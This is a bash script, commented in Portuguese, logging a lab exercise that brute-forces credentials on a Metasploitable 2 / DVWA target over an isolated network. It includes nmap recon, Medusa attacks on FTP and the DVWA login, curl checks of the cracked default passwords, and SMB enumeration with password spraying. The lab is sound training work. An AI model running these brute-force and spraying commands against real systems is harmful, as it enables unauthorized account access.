#!/bin/bash
# Comandos usados no desafio de Brute Force com Medusa
# Ambiente real do laboratorio: Kali Linux 192.168.56.102 (atacante)
#                                Metasploitable 2 192.168.56.101 (alvo)
# Rede host-only isolada (VirtualBox Host-Only Ethernet Adapter, 192.168.56.0/24)
#
# Ajuste o IP abaixo caso o seu ambiente gere IPs diferentes.

IP="192.168.56.101"

echo "== Teste de conectividade =="
ping -c 4 "$IP"

echo "== Reconhecimento =="
nmap -sV -p 21,22,139,445,80 "$IP"

echo "== Ataque 1: Forca bruta FTP (RESULTADO: SUCESSO - msfadmin:msfadmin) =="
medusa -h "$IP" -U ../wordlists/users.txt -P ../wordlists/passwords.txt -M ftp | tee resultado_ftp.txt

echo "== Validacao manual do FTP =="
# ftp $IP
# Name: msfadmin  Password: msfadmin  -> 230 Login successful.

echo "== Ataque 2: Forca bruta no formulario web do DVWA =="
# OBS: o modulo web-form do Medusa v2.3 apresentou "error code 404" e encerrou
# prematuramente neste ambiente (Kali 2026.3 + Apache 2.2.8 do Metasploitable).
# Tentativas de contorno documentadas no README (F=Login failed x S=index.php,
# -v 6, -T 1). A vulnerabilidade foi comprovada manualmente via curl (abaixo).
medusa -h "$IP" -U ../wordlists/users.txt -P ../wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -T 10 | tee resultado_dvwa.txt

echo "== Validacao manual do DVWA via curl (RESULTADO: admin:password = SUCESSO) =="
curl -i -d "username=msfadmin&password=msfadmin&Login=Login" "http://$IP/dvwa/login.php"   # falha -> Location: login.php
curl -i -d "username=admin&password=password&Login=Login" "http://$IP/dvwa/login.php"       # sucesso -> Location: index.php

echo "== Ataque 3: Enumeracao + password spraying em SMB (NAO EXECUTADO neste ciclo) =="
enum4linux -U "$IP" | tee enum_smb.txt
medusa -h "$IP" -U ../wordlists/users_smb.txt -p "123456" -M smbnt | tee resultado_smb.txt
